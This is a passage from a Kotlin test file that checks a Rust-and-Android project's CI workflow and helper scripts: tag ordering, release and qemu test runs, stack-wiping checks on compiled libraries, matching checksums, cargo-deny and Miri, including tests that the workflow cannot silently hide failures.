            "[[ \"\$tag\" =~ \$re ]]",
            "grep -E \"\$re\"",
            "grep -vxF -- \"\$tag\"",
            "--sort=-v:refname",
            "sort -V | tail -1",
            // Final review, B2-1: the commit descends from the commit of every earlier vX.Y.Z, not only the newest one, so
            // a wrong tag left in the repository (its own run refused it) cannot be the only reference.
            "for t in \$earlier; do",
            "git merge-base --is-ancestor \"refs/tags/\$t^{commit}\" \"\$sha\"",
            "no desciende del de \$t: no se firma.",
            "exit 1",
        )) if (needed !in code) problems += "check-tag-order.sh without: $needed"
        if ("--is-ancestor \"\$prev^{commit}\"" in code) problems += "check-tag-order.sh still checks only the newest earlier tag"
        if ("'v[0-9]*'" in code) problems += "check-tag-order.sh still lists 'v[0-9]*'"
        if ("[0-9]+\\." in code) problems += "check-tag-order.sh still allows leading zeros"
        // Round 2 (m-B, m-C): the success message names the earlier tag, and the redundant equality test is gone.
        if ("es mayor que la anterior (\$prev) y su commit desciende del de \$prev." !in code) problems += "check-tag-order.sh success message"
        if ("[ \"\$prev\" = \"\$tag\" ]" in code) problems += "check-tag-order.sh keeps [ \"\$prev\" = \"\$tag\" ]"
        return problems
    }

    /** m-5: no message of check-manifest.sh says «APK» outright: it says the kind of file it checks. */
    private fun manifestMessages(script: String): List<String> =
        script.lines().filter { l -> !l.trimStart().startsWith("#") && Regex("(fail|echo) \"").containsMatchIn(l) && "APK" in l && "usage" !in l }
            .filterNot { "el APK o el AAB" in it || "ruta/al.apk" in it }
            .map { it.trim() }

    /**
     * 3.0, task 1.8 (R-C of the director's audit): the nucleo job tests the core also as the APK builds it (release),
     * with the software backends of the RustCrypto crates, and on aarch64 and armv7 under Ubuntu's qemu, with no action
     * of a third party; after the plain tests. The problems found, or none.
     *
     * M-5 of its review: the step is these lines and no other, so nothing in it can hide a failure (continue-on-error,
     * «|| true», «set +e», a pipe, an «if:»); a run without «shell:» is `bash -e`. To change the step, change them here.
     */
    private val releaseSoftAndQemuStep = """
        - name: Tests in release, with software backends and on aarch64 and armv7 (R-C)
        working-directory: nucleo
        run: |
        cargo test --locked --release
        RUSTFLAGS='--cfg aes_backend="soft" --cfg polyval_backend="soft" --cfg chacha20_backend="soft" --cfg poly1305_backend="soft" --cfg sha1_backend="soft" --cfg sha2_backend="soft" --cfg keccak_backend="soft" --cfg curve25519_dalek_backend="serial"' \
        cargo test --locked --release --target-dir target/soft
        sudo apt-get update -q
        sudo apt-get install -y -q --no-install-recommends qemu-user gcc-aarch64-linux-gnu libc6-dev-arm64-cross gcc-arm-linux-gnueabihf libc6-dev-armhf-cross
        rustup target add aarch64-unknown-linux-gnu armv7-unknown-linux-gnueabihf
        export CARGO_TARGET_AARCH64_UNKNOWN_LINUX_GNU_LINKER=aarch64-linux-gnu-gcc
        export CARGO_TARGET_AARCH64_UNKNOWN_LINUX_GNU_RUNNER="qemu-aarch64 -cpu max -L /usr/aarch64-linux-gnu"
        export CARGO_TARGET_ARMV7_UNKNOWN_LINUX_GNUEABIHF_LINKER=arm-linux-gnueabihf-gcc
        export CARGO_TARGET_ARMV7_UNKNOWN_LINUX_GNUEABIHF_RUNNER="qemu-arm -cpu max -L /usr/arm-linux-gnueabihf"
        cargo test --locked --release --target aarch64-unknown-linux-gnu
        bash ../scripts/nucleo/todos-con-tests.sh cargo test --locked --release --target armv7-unknown-linux-gnueabihf
    """.trimIndent().lines()

    private fun releaseSoftAndQemu(y: String): List<String> {
        val name = releaseSoftAndQemuStep.first().removePrefix("- name: ")
        val paso = step(y, "nucleo", name) ?: return listOf("the nucleo job has no step «$name»")
        val problems = mutableListOf<String>()
        if (stepIndex(y, "nucleo", name) < stepIndex(y, "nucleo", "Tests")) problems += "the R-C step runs before the plain tests"
        val lineas = paso.map { it.trim() }.filter { it.isNotEmpty() }
        for (l in releaseSoftAndQemuStep - lineas.toSet()) problems += "the R-C step lacks «$l»"
        for (l in lineas - releaseSoftAndQemuStep.toSet()) problems += "the R-C step has something else: «$l»"
        if (problems.isEmpty() && lineas != releaseSoftAndQemuStep) problems += "the R-C step has its lines repeated or in another order"
        // Nor does the job, or the whole workflow, hide it.
        val job = lines(y).filter { it.first == "nucleo" }.map { it.second }
        for (l in job.filter { Regex("^    (continue-on-error|if|defaults):").containsMatchIn(it) }) problems += "the nucleo job has «${l.trim()}»"
        if (Regex("(?m)^defaults:").containsMatchIn(y)) problems += "the workflow has another shell or directory by default"
        return problems
    }

    @Test fun theCoreIsTestedInReleaseWithSoftwareBackendsAndUnderQemu() {
        assertEquals(emptyList<String>(), releaseSoftAndQemu(yaml))
        fun altered(from: String, to: String): String {
            assertTrue(from, from in yaml)
            return yaml.replaceFirst(from, to).also { assertTrue("the alteration changes the YAML", it != yaml) }
        }
        assertTrue(releaseSoftAndQemu(altered("- name: Tests in release, with software backends and on aarch64 and armv7 (R-C)", "- name: Other")).isNotEmpty())
        assertTrue(releaseSoftAndQemu(altered("          cargo test --locked --release\n", "          cargo test --locked\n")).isNotEmpty())
        assertTrue(releaseSoftAndQemu(altered("--cfg keccak_backend=\"soft\"", "")).isNotEmpty())
        assertTrue(releaseSoftAndQemu(altered(" --cfg curve25519_dalek_backend=\"serial\"", "")).isNotEmpty())
        assertTrue(releaseSoftAndQemu(altered("cargo test --locked --release --target armv7-unknown-linux-gnueabihf", "true")).isNotEmpty())
        assertTrue(releaseSoftAndQemu(altered("bash ../scripts/nucleo/todos-con-tests.sh cargo test --locked --release", "cargo test --locked --release")).isNotEmpty())
        assertTrue(releaseSoftAndQemu(altered("qemu-aarch64 -cpu max", "qemu-aarch64")).isNotEmpty())
        // M-5 of its review: the step still fails when a test does.
        val nombre = "- name: Tests in release, with software backends and on aarch64 and armv7 (R-C)\n"
        val soft = "cargo test --locked --release --target-dir target/soft\n"
        val arm64 = "          cargo test --locked --release --target aarch64-unknown-linux-gnu\n"
        for ((que, copia) in mapOf(
            "continue-on-error" to altered(nombre, "$nombre        continue-on-error: true\n"),
            "|| true, the software run" to altered(soft, soft.trimEnd() + " || true\n"),
            "|| true, aarch64" to altered(arm64, arm64.trimEnd() + " || true\n"),
            "|| on its own line" to altered(arm64, arm64.trimEnd() + " \\\n            || true\n"),
            "a pipe" to altered(arm64, arm64.trimEnd() + " | tail -1\n"),
            "; true" to altered(soft, soft.trimEnd() + "; true\n"),
            "set +e" to altered("          cargo test --locked --release\n", "          set +e\n          cargo test --locked --release\n"),
            "exit 0" to altered("          cargo test --locked --release\n", "          cargo test --locked --release\n          exit 0\n"),
            "if: false" to altered(nombre, "$nombre        if: false\n"),
            "another shell" to altered(nombre, "$nombre        shell: sh {0}\n"),
            "--no-run" to altered(arm64, arm64.trimEnd() + " --no-run\n"),
        )) assertTrue(que, releaseSoftAndQemu(copia).isNotEmpty())
        val job = Regex("""(?m)^  nucleo:\n""").find(yaml)!!.value
        assertTrue("the whole job", releaseSoftAndQemu(altered(job, "$job    continue-on-error: true\n")).isNotEmpty())
        assertTrue(releaseSoftAndQemu(altered("CARGO_TARGET_ARMV7_UNKNOWN_LINUX_GNUEABIHF_RUNNER=\"qemu-arm", "CARGO_TARGET_ARMV7_UNKNOWN_LINUX_GNUEABIHF_RUNNER=\"true")).isNotEmpty())
    }

    /** Part 3, task 3.5, step 3 (R40-3): what todos-con-tests.sh, which runs the armv7 tests and those with canario, says of a run made up here. */
    @Test fun aBinaryWithNoTestFailsTheRunOfTheCore() {
        val nucleo = File(repo, "nucleo")
        val tests = File(nucleo, "tests").listFiles()!!.filter { it.extension == "rs" }.map { "tests/${it.name}" }.sorted()
        val sinArnes = mapOf(
            "tests/pila.rs" to "pila: 77 casos, 5 veces cada uno", "tests/semillas.rs" to "semillas: 38, sin fallos",
            "tests/direcciones.rs" to "direcciones: cabe en un hueco de 64 MiB y 4 KiB",
        )
        // A new one without the harness needs its line in the script, and here.
        assertEquals(sinArnes.keys, Regex("""\[\[test]]\nname = "(\w+)"\nharness = false""").findAll(File(nucleo, "Cargo.toml").readText()).map { "tests/${it.groupValues[1]}.rs" }.toSet())
        fun resultado(n: Int) = "test result: ok. $n passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in 0.00s"
        // What each of the two runs of the CI may leave with no test, and what it says then.
        for ((orden, vacio, dice0) in listOf(
            Triple(listOf("--target", "armv7-unknown-linux-gnueabihf"), "tests/canario.rs", resultado(0)),
            Triple(listOf("--features", "canario"), "tests/direcciones.rs", "direcciones: solo se mide en 32 bits"),
        )) {
            val bueno = (listOf("unittests src/lib.rs") + tests).flatMap { listOf("     Running $it (target/x)", if (it == vacio) dice0 else sinArnes[it] ?: resultado(3)) } +
                listOf("   Doc-tests clavero_nucleo", resultado(0))
            fun corre(lineas: List<String>, codigo: Int = 0): Pair<Int, String> {
                val p = ProcessBuilder(listOf("bash", "../scripts/nucleo/todos-con-tests.sh", "sh", "-c", "cat; exit $codigo") + orden).directory(nucleo).redirectErrorStream(true).start()
                p.outputStream.use { it.write((lineas.joinToString("\n") + "\n").toByteArray()) }
                val dice = p.inputStream.readBytes().decodeToString()
                return p.waitFor() to dice
            }
            corre(bueno).let { (sale, dice) -> assertEquals(dice, 0, sale) }
            assertEquals("the failure of cargo is its own", 101, corre(bueno, 101).first)
            for (cual in listOf("src/lib.rs") + tests - vacio) {
                val en = bueno.indexOfFirst { " $cual " in it }
                for (nada in listOf(resultado(0), "", "direcciones: solo se mide en 32 bits")) corre(bueno.toMutableList().also { it[en + 1] = nada }).let { (sale, dice) ->
                    assertTrue("$cual: $dice", sale == 1 && "::error::$cual: ningún test" in dice)
                }
                corre(bueno.filterIndexed { i, _ -> i != en && i != en + 1 }).let { (sale, dice) -> assertTrue("$cual: $dice", sale == 1 && "::error::$cual: no se ha ejecutado" in dice) }
            }
            corre(bueno.map { if (it.startsWith("semillas")) "semillas: 0, sin fallos" else it }).let { (sale, dice) -> assertTrue(dice, sale == 1 && "tests/semillas.rs: ningún test" in dice) }
        }
    }

    /**
     * Part 3, task 3.5 (P-3): what pila-entradas.sh, which both measures of the stack use, says of a list made up here: the names must be the
     * ones it has, no more and no fewer, and both controls must go down what they go down on purpose. And, since task 3.12, the gate: no entry
     * that wipes goes down more than the zone over 1.5 (R74), no copy is left and the zone always fits.
     */
    @Test fun theMeasureOfTheStackIsBelievedOnlyWhole() {
        fun corre(orden: String, entra: String = ""): String {
            val p = ProcessBuilder("bash", "-c", "set -euo pipefail; source scripts/nucleo/pila-entradas.sh; $orden").directory(repo).redirectErrorStream(true).start()
            p.outputStream.use { it.write(entra.toByteArray()) }
            return p.inputStream.readBytes().decodeToString().trim().also { assertEquals(it, 0, p.waitFor()) }
        }
        val nombres = corre("nombres_de_la_pila").lines()
        assertEquals(nombres.size, nombres.toSet().size)
        val lineas = nombres.associateWith { "$it: 9000 a 9000; sin filtro, 9000" } +
            mapOf("Control de 64 KiB" to "Control de 64 KiB: 65560 a 65560; sin filtro, 65560", "Control disperso" to "Control disperso: 4096 a 4096; sin filtro, 65528")
        val borrado = listOf("Copias sin borrar: 4", "Copias tras borrar: 0", "No cabe: 0")
        fun mal(de: Collection<String>, antes: List<String> = borrado) = corre("mal_la_pila \"$(cat)\" NewByteArray", (antes + de).joinToString("\n"))
        val otra = "NewByteArray: 9000 a 9000; sin filtro, 9000"
        assertEquals("", mal(lineas.values + otra))
        assertTrue("falta NewByteArray" in mal(lineas.values))
        for (n in nombres) assertTrue(n, "falta $n" in mal((lineas - n).values + otra))
        assertTrue("sobra Otra" in mal(lineas.values + otra + "Otra: 9000 a 9000; sin filtro, 9000"))
        assertTrue("sobra Huella" in mal(lineas.values + otra + lineas.getValue("Huella")))
        assertTrue("no se espera" in mal(lineas.values + otra + "un dato"))
        // The scattered one, as only the filter sees it (P-1): it is the red of the measure without it.
        for ((que, sale) in listOf(
            "Control disperso" to "4096 a 4096; sin filtro, 4096", "Control de 64 KiB" to "4096 a 4096; sin filtro, 65560",
            "Control de 64 KiB" to "65560 a 65560; sin filtro, 81928", "Control de 64 KiB" to "65560 a 65560; sin filtro, 4096",
        )) assertTrue("$que: $sale", mal((lineas + (que to "$que: $sale")).values + otra).startsWith(que))
        // The wiping: a line missing, twice or with another number.
        for (l in borrado) for (antes in listOf(borrado - l, borrado + l, borrado - l + (l.dropLast(1) + "1"))) {
            assertTrue("$antes", mal(lineas.values + otra, antes).startsWith("el borrado: falta «$l»"))
        }
        val zona = corre("zona_de_la_pila").toInt()
        assertTrue("above 128 KiB it is the director's: $zona", zona in 4096..128 * 1024 && zona % 4096 == 0)
        fun conLaMas(nombre: String, baja: Int) = lineas + (nombre to "$nombre: 9000 a $baja; sin filtro, 90000")
        val cabe = zona * 2 / 3
        assertEquals("", mal(conLaMas("Argon2id", cabe).values + otra))
        assertEquals("pasan de la zona ($zona bytes) entre 1,5: ${cabe + 1} Argon2id", mal(conLaMas("Argon2id", cabe + 1).values + otra))
        // Those that do not wipe do not count, and only those.
        val noBorran = corre("medidas_que_no_borran").lines()
        assertEquals(listOf("Versión", "Autoprueba, que no borra", "Huella", "Archivo firmado, nuevo", "Archivo firmado, empezar a comprobar", "Sesión, bloquear"), noBorran)
        for (n in nombres.filterNot { it.startsWith("Control ") }) assertEquals(n, n in noBorran, mal(conLaMas(n, 200_000).values + otra).isEmpty())
        assertEquals("La más honda de las que borran: Argon2id, 70000 bytes; por 1,5, a 4 KiB: 104 KiB", corre("la_mas_honda \"$(cat)\"", conLaMas("Argon2id", 70_000).values.joinToString("\n")))
    }

    private fun bash(orden: String, entra: String = ""): Pair<Int, String> {
        val p = ProcessBuilder("bash", "-c", orden).directory(repo).redirectErrorStream(true).start()
        p.outputStream.use { it.write(entra.toByteArray()) }
        val dice = p.inputStream.readBytes().decodeToString().trim()
        return p.waitFor() to dice
    }

    /**
     * B-3 and B-4 of the review of task 3.12: what comprobar-pila-so.sh reads in the .so (pila-saltos.sh), with what llvm-objdump says of
     * the real functions. In an entry that wipes, every jump, every condition and everything that writes `pc` and is not a return counts;
     * and poner_a_cero has the whole zone in its frame and writes it in a loop, which is not the one that touches the new pages.
     */
    @Test fun theExamOfTheSoSeesEveryJumpAndTheWholeZone() {
        fun objdump(nombre: String, lineas: List<String>) = "\n00001000 <clavero_nucleo::$nombre>:\n" + lineas.joinToString("") { l ->
            "    ${l.substringBefore(' ')}: ${if (" bmi " in l) "d4d4" else "0000"}     \t${l.substringAfter(' ').replaceFirst(" ", "\t")}\n"
        }
        val trabajo = "0x50 <clavero_nucleo::pila::trabajo::<(), clavero_nucleo::jni::entrada<(), clavero_nucleo::jni::una::{closure#0}>::{closure#0}>>"
        val borrar = "0x60 <clavero_nucleo::pila::borrar_pila>"
        fun noBorra(vararg lineas: String): String {
            val (sale, dice) = bash("set -euo pipefail; source scripts/nucleo/pila-saltos.sh; t=\"\$(mktemp)\"; trap 'rm -f \"\$t\"' EXIT; saltos_de > \"\$t\"; no_borra \"\$t\" jni::una", objdump("jni::una", lineas.toList()))
            return dice.also { assertEquals(it, 0, sale) }
        }
        val armv7 = listOf("1000 push {r4, lr}", "1002 bl $trabajo", "1006 mov r4, r0", "1008 bl $borrar @ imm = #-0xa1dc", "100c mov r0, r4", "100e pop {r4, pc}")
        for (bien in listOf(
            armv7, listOf("1000 callq $trabajo", "1005 popq %rax", "1006 jmp $borrar"), listOf("1000 bl $trabajo", "1004 b $borrar"), armv7.dropLast(1) + "100e ldr pc, [sp], #4",
            armv7.dropLast(1) + "100e bx lr", armv7.dropLast(1) + "100e ldm sp!, {r4, pc}", listOf("1000 bl $trabajo", "1004 bl $borrar", "1008 ret"), armv7 + "1010 str r0, [r1]",
        )) assertEquals("$bien", "", noBorra(*bien.toTypedArray()))
        val dentro = "0x100c <clavero_nucleo::jni::una+0xc>"
        for (mal in listOf(
            "ldr pc, [r0]", "ldr.w pc, [pc, r0, lsl #2]", "mov pc, r0", "add pc, r0", "ldm r0!, {r4, pc}", "popne {r4, pc}", "blx r3", "blxeq r3", "bxne lr", "bxeq r0", "it ne", "itt eq", "bne $dentro",
            "b $dentro", "cbz r0, $dentro", "b.ne $dentro", "b.w $dentro", "tbnz w0, #0x0, $dentro", "blr x8", "br x8", "jne $dentro", "jmp $dentro", "jmpq *%rax", "notrack jmpq *%rax", "loop $dentro", "tbb [pc, r0]",
        )) assertTrue(mal, noBorra(*(armv7.take(3) + "1007 $mal" + armv7.drop(3)).toTypedArray()).isNotEmpty())
        // The same two calls, but one of them only sometimes.
        for (si in listOf("blne $borrar", "bne $borrar", "b.eq $borrar", "je $borrar")) assertTrue(si, noBorra("1000 bl $trabajo", "1004 $si", "1008 ret").isNotEmpty())

        // S-3: d4d4 is `bmi`, and the filler of the linker only where nothing arrives.
        val relleno = "bmi 0xfbc <clavero_nucleo::otra+0x8>"
        for (acaba in listOf(armv7, armv7.dropLast(1) + "100e bx lr", listOf("1000 bl $trabajo", "1004 b.w $borrar"))) {
            assertEquals("$acaba", "", noBorra(*(acaba + "1010 $relleno" + "1012 $relleno").toTypedArray()))
        }
        for (i in 1 until armv7.size) assertTrue("$i", noBorra(*(armv7.take(i) + "1007 $relleno" + armv7.drop(i)).toTypedArray()).isNotEmpty())

        val zona = bash("source scripts/nucleo/pila-entradas.sh; zona_de_la_pila").second.toInt()
        val x = { n: Int -> "0x" + n.toString(16) }
        fun mal(lineas: List<String>): String {
            val (sale, dice) = bash("set -euo pipefail; source scripts/nucleo/pila-saltos.sh; no_pone_a_cero $zona", objdump("pila::poner_a_cero", lineas) + objdump("otra", listOf("2000 ret")))
            return dice.also { assertEquals(it, 0, sale) }
        }
        val yo = "<clavero_nucleo::pila::poner_a_cero+0x8>"
        fun arm64(k: Int) = listOf(
            "1000 sub x9, sp, #${x(k)}, lsl #12  // =${x(k shl 12)}", "1008 sub sp, sp, #0x1, lsl #12   // =0x1000", "100c str xzr, [sp]", "1010 cmp sp, x9", "1014 b.ne 0x1008 $yo", "1018 mov x9, sp",
            "1020 str xzr, [x9, x8]", "1024 add x8, x8, #0x8", "1028 b.ne 0x1020 $yo", "1030 add sp, sp, #${x(k)}, lsl #12  // =${x(k shl 12)}", "1034 ret",
        )
        fun thumb(n: Int) = listOf("1000 sub.w sp, sp, #${x(n)}", "1008 adds r3, r1, r2", "100c strd r0, r0, [r3]", "1010 bne 0x1008 $yo @ imm = #-0x10", "1014 add.w sp, sp, #${x(n)}", "1018 bx lr")
        // On x86_64 the last 128 bytes are the red zone, which is also of this frame.
        fun x86(n: Int) = listOf(
            "1000 subq \$0x1000, %rsp           # imm = 0x1000", "1004 movq \$0x0, (%rsp)", "1008 jne 0x1000 $yo", "1010 movq \$0x0, -0x80(%rsp,%rax,8)", "1014 addq \$0x8, %rax", "1018 jne 0x1010 $yo",
            "1020 addq \$${x(n)}, %rsp          # imm = ${x(n)}", "1028 retq",
        )
        for (bien in listOf(arm64(zona shr 12), thumb(zona), x86(zona - 128), x86(zona))) assertEquals("$bien", "", mal(bien))
        for (corto in listOf(arm64((zona shr 12) - 1), thumb(zona - 8), x86(zona - 136))) assertTrue("$corto", "marco" in mal(corto))
        for ((lineas, guarda) in listOf(arm64(zona shr 12) to "str xzr, [x9", thumb(zona) to "strd", x86(zona) to "movq \$0x0, -0x80")) {
            assertTrue(guarda, "bucle" in mal(lineas.filter { guarda !in it }))
        }
        // S-4: the red zone, only if it is written; and one way out, or two halves would add up to a zone.
        val sinRoja = { n: Int -> x86(n).map { it.replace("-0x80(%rsp,", "0x80(%rsp,") } }
        assertEquals("", mal(sinRoja(zona)))
        assertTrue("marco" in mal(sinRoja(zona - 128)))
        for ((mitad, vuelve) in listOf(arm64(zona shr 13) to "ret", thumb(zona / 2) to "bx lr", thumb(zona / 2) to "pop {r4, pc}", x86(zona / 2) to "retq")) {
            assertTrue(vuelve, "salidas" in mal(mitad.dropLast(1) + "1034 $vuelve" + mitad.takeLast(2).first() + "103c $vuelve"))
        }
        assertTrue("salidas" in mal(arm64(zona shr 12).dropLast(1)))
        // Once, and not in a loop.
        assertTrue("bucle" in mal(arm64(zona shr 12).filter { "1028" !in it }))
        assertTrue("está" in bash("source scripts/nucleo/pila-saltos.sh; no_pone_a_cero $zona", objdump("otra", thumb(zona))).second)
    }

    /**
     * M-1 of the review of task 3.12: the .so of the APK is made by build, and the one that is examined, by nucleo. Both give the SHA-256 of
     * each .text, and misma-so, which firma waits for, wants them the same. Without one of the three sums it does not pass.
     */
    @Test fun theSoOfTheApkIsTheOneThatIsExamined() {
        fun head(y: String, job: String) = lines(y).filter { it.first == job }.map { it.second }.filter { it.isNotBlank() && !it.trimStart().startsWith("#") }
        fun problems(y: String): List<String> {
            val cabeza = head(y, "misma-so").takeWhile { it != "    steps:" }
            val esperada = listOf("  misma-so:", "    needs: [build, nucleo]", "    runs-on: ubuntu-26.04", "    timeout-minutes: 5", "    permissions: {}")
            val pasos = head(y, "misma-so").dropWhile { it != "    steps:" }.drop(1)
            return listOfNotNull(
                "misma-so: $cabeza".takeIf { cabeza != esperada },
                "its steps: $pasos".takeIf { pasos.count { it.startsWith("      - ") } != 1 || pasos.take(5).map { it.trim() } != listOf("- name: The .so of the APK is the one that was examined", "env:", "DEL_APK: \${{ needs.build.outputs.text }}", "EXAMINADA: \${{ needs.nucleo.outputs.text }}", "run: |") },
                "nucleo does not give it".takeIf { "    outputs:\n      text: \${{ steps.text.outputs.text }}\n" !in head(y, "nucleo").takeWhile { it != "    steps:" }.joinToString("\n", postfix = "\n") },
                "the sum of nucleo is not after the exam".takeIf { stepIndex(y, "nucleo", "The .text of the .so that were examined") <= stepIndex(y, "nucleo", "Every entry of the .so wipes its stack") },
                "the sum of build is not of the APK".takeIf { stepIndex(y, "build", "The .text of the .so in the APK") <= stepIndex(y, "build", "Check the core's .so in the APK") },
            ) + fixedStepProblems(y) + nucleoStepProblems(y)
        }
        assertEquals(emptyList<String>(), problems(yaml))
        for ((from, to) in listOf(
            "    needs: [build, nucleo]\n" to "    needs: [build]\n", "EXAMINADA: \${{ needs.nucleo.outputs.text }}" to "EXAMINADA: \${{ needs.build.outputs.text }}",
            "    needs: [build, nucleo]\n" to "    needs: [build, nucleo]\n    if: always()\n", "suma-text.sh \"\$RUNNER_TEMP/so/lib\"" to "suma-text.sh \"\$RUNNER_TEMP/jniLibs\"",
            "suma-text.sh \"\$RUNNER_TEMP/jniLibs\"" to "suma-text.sh \"\$RUNNER_TEMP/so/lib\"", "    permissions: {}\n" to "",
        )) assertTrue(to, from in yaml && problems(yaml.replaceFirst(from, to)).isNotEmpty())

        val script = step(yaml, "misma-so", "The .so of the APK is the one that was examined")!!.dropWhile { it.trim() != "run: |" }.drop(1).joinToString("\n")
        fun run(apk: String, examined: String) = ProcessBuilder("bash", "-e", "-c", script).redirectErrorStream(true).redirectOutput(File(tmp.root, "log"))
            .apply { environment() += mapOf("DEL_APK" to apk, "EXAMINADA" to examined) }.start().waitFor()
        val (a, b, c) = listOf("a", "b", "c").map { it.repeat(64) }
        val good = "arm64-v8a=$a armeabi-v7a=$b x86_64=$c"
        assertEquals(0, run(good, good))
        for (bad in listOf("", "x", good.substringBeforeLast(" "), "arm64-v8a=$a armeabi-v7a=$b x86_64=", "$good\n$good", "$good ")) assertTrue("«$bad»", run(bad, bad) != 0)
        for (i in listOf(a, b, c)) assertTrue(i, run(good.replace(i, "d".repeat(64)), good) != 0 && run(good, good.replace(i, "d".repeat(64))) != 0)

        // And the sum itself: one line, of the .text of each, and nothing when it cannot be read.
        val ndk = File(tmp.root, "ndk/toolchains/llvm/prebuilt/linux-x86_64/bin").apply { mkdirs() }
        File(ndk, "llvm-objcopy").apply { writeText("#!/usr/bin/env bash\n[ \"\$1\" = --dump-section ] && [ \"\$4\" = /dev/null ] && cp \"\$3\" \"\${2#.text=}\"\n"); setExecutable(true) }
        val so = File(tmp.root, "jniLibs")
        for (abi in listOf("arm64-v8a", "armeabi-v7a", "x86_64")) File(so, "$abi/libclavero_nucleo.so").apply { parentFile!!.mkdirs(); writeText(abi) }
        fun suma() = bash("ANDROID_NDK_HOME='${File(tmp.root, "ndk").path}' bash scripts/nucleo/suma-text.sh '${so.path}'")
        fun sha(t: String) = java.security.MessageDigest.getInstance("SHA-256").digest(t.toByteArray()).joinToString("") { "%02x".format(it) }
        assertEquals(0 to listOf("arm64-v8a", "armeabi-v7a", "x86_64").joinToString(" ") { "$it=${sha(it)}" }, suma())
        File(so, "x86_64/libclavero_nucleo.so").writeText("")
        assertTrue(suma().first != 0)
        File(so, "x86_64/libclavero_nucleo.so").delete()
        assertTrue(suma().first != 0)
    }

    /**
     * 3.0, end of part 1: steps of the nucleo job, these lines and no other. Info-1 of the review of task 1.7 ter: with
     * `panic = "abort"` the core does not build, and for that reason (NucleoFuenteTest only reads the guard).
     */
    private fun sumOfTheText(from: String) = """
            id: text
            run: |
            text="${'$'}(bash scripts/nucleo/suma-text.sh "$from")"
            echo "text=${'$'}text" >> "${'$'}GITHUB_OUTPUT"
        """

    private val nucleoSteps = mapOf(
        // Part 0 bis: the buffer of the test field too, whose code only exists with its feature (here and in [miriJob]).
        "Tests" to """
            working-directory: nucleo
            run: |
            cargo test --locked
            bash ../scripts/nucleo/todos-con-tests.sh cargo test --locked --features canario
            cargo test --locked --features prueba-abort
            cargo test --locked --features prueba-campo
        """,
        "With panic = \"abort\" the core does not build" to """
            working-directory: nucleo
            run: |
            if CARGO_PROFILE_DEV_PANIC=abort cargo check --locked 2> "@RUNNER_TEMP/abort.txt"; then
            echo "::error::the core builds with panic = abort"
            exit 1
            fi
            grep -F 'must be built with panic = "unwind"' "@RUNNER_TEMP/abort.txt"
        """,
        // Part 3, task 3.12: the two gates of the wiping of the stack, without an emulator.
        "The stack through the bridge, without ART" to "run: bash scripts/nucleo/pila-puente.sh",
        "Every entry of the .so wipes its stack" to """
            working-directory: nucleo
            run: |
            export CARGO_TARGET_AARCH64_LINUX_ANDROID_RUSTFLAGS="@RNUCLEO_RUSTFLAGS" CARGO_TARGET_ARMV7_LINUX_ANDROIDEABI_RUSTFLAGS="@RNUCLEO_RUSTFLAGS" CARGO_TARGET_X86_64_LINUX_ANDROID_RUSTFLAGS="@RNUCLEO_RUSTFLAGS"
            bash ../scripts/nucleo/comprobar-pila-so.sh "@RUNNER_TEMP/jniLibs"
        """.replace("@RNUCLEO", "${'$'}NUCLEO"),
        "The .text of the .so that were examined" to sumOfTheText("@RUNNER_TEMP/jniLibs"),
        // RA-9 of the branch review.
        "Licences, bans, sources and advisories (cargo-deny)" to """
            working-directory: nucleo
            run: cargo deny --locked check
        """,
    ).mapValues { (_, v) -> v.trimIndent().replace("@R", "${'$'}R").lines() }.mapValues { (_, v) -> v.map { it.trim() } }

    private fun nucleoStepProblems(y: String): List<String> = nucleoSteps.mapNotNull { (name, expected) ->
        val found = step(y, "nucleo", name)?.drop(1)?.map { it.trim() }?.filter { it.isNotEmpty() }
        if (found == expected) null else "«$name»: $found"
    }

    @Test fun theCoreRefusesAbort() {
        assertEquals(emptyList<String>(), nucleoStepProblems(yaml))
        for ((from, to) in listOf(
            "if CARGO_PROFILE_DEV_PANIC=abort cargo check" to "if cargo check",
            "            exit 1\n          fi\n          grep -F 'must be built" to "          fi\n          grep -F 'must be built",
            "          cargo test --locked --features prueba-campo\n" to "",
            "bash ../scripts/nucleo/todos-con-tests.sh cargo test --locked --features canario" to "cargo test --locked --features canario",
            "        run: bash scripts/nucleo/pila-puente.sh\n" to "        run: bash scripts/nucleo/pila-puente.sh || true\n",
            "        run: bash scripts/nucleo/pila-puente.sh\n" to "        if: false\n        run: bash scripts/nucleo/pila-puente.sh\n",
            "          bash ../scripts/nucleo/comprobar-pila-so.sh \"\$RUNNER_TEMP/jniLibs\"\n" to "          true\n",
            // RA-9: the licences and the sources have no other check.
            "        run: cargo deny --locked check\n" to "        run: cargo deny --locked check || true\n",
            "        run: cargo deny --locked check\n" to "        run: cargo deny --locked check bans\n",
            "        run: cargo deny --locked check\n" to "        if: false\n        run: cargo deny --locked check\n",
        )) {
            assertTrue(from, from in yaml)
            assertTrue(from, nucleoStepProblems(yaml.replaceFirst(from, to)).isNotEmpty())
        }
    }

    /**
     * R90 of the director: Miri in its own job, these lines and no other, so nothing skips it, hides its failure or gives it more
     * than reading. AD-06: also on the key derivations, whose probe of the memory is `unsafe`. RA-3 and RA-4 of the branch review
     * of part 1: also on the tests that read the memory of a cipher after it is dropped, and a filter that finds no test fails.
     */
    private val miriJob = """
        |  miri:
        |    name: miri (¤{{ matrix.parte }})
        |    runs-on: ubuntu-26.04
        |    timeout-minutes: 45
        |    strategy:
        |      fail-fast: false
        |      matrix:
        |        include:
        |ROWS
        |    steps:
        |      - uses: CHECKOUT
        |        with:
        |          persist-credentials: false
        |      - name: Install the nightly with Miri
        |        run: rustup toolchain install nightly-2026-11-15 --profile minimal --component miri,rust-src
        |      - name: Miri (the allocator, the secrets, the primitives with unsafe or passwords and the wiping)
        |        working-directory: nucleo
        |        env:
        |          TESTS: ¤{{ matrix.tests }}
        |        run: |
        |          set -o pipefail
        |          export MIRIFLAGS="-Zmiri-env-set=PROPTEST_CASES=8 -Zmiri-env-set=PROPTEST_DISABLE_FAILURE_PERSISTENCE=true"
        |          mapfile -t filtros <<< "¤TESTS"
        |          for tests in "¤{filtros[@]}"; do
        |            cargo +nightly-2026-11-15 miri test --locked ¤tests | tee "¤RUNNER_TEMP/miri.txt"
        |            if ! grep -qE '^test result: ok[.] [1-9][0-9]* passed' "¤RUNNER_TEMP/miri.txt"; then
        |              echo "::error::Miri ran no test with «¤tests»"
        |              exit 1
        |            fi
        |          done
    """.trimMargin().replace("CHECKOUT", "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1").replace('¤', '$').trimEnd().lines()

    /** What Miri ran when it was a step of nucleo (run 223): between all the rows, all of it, and each filter once. */
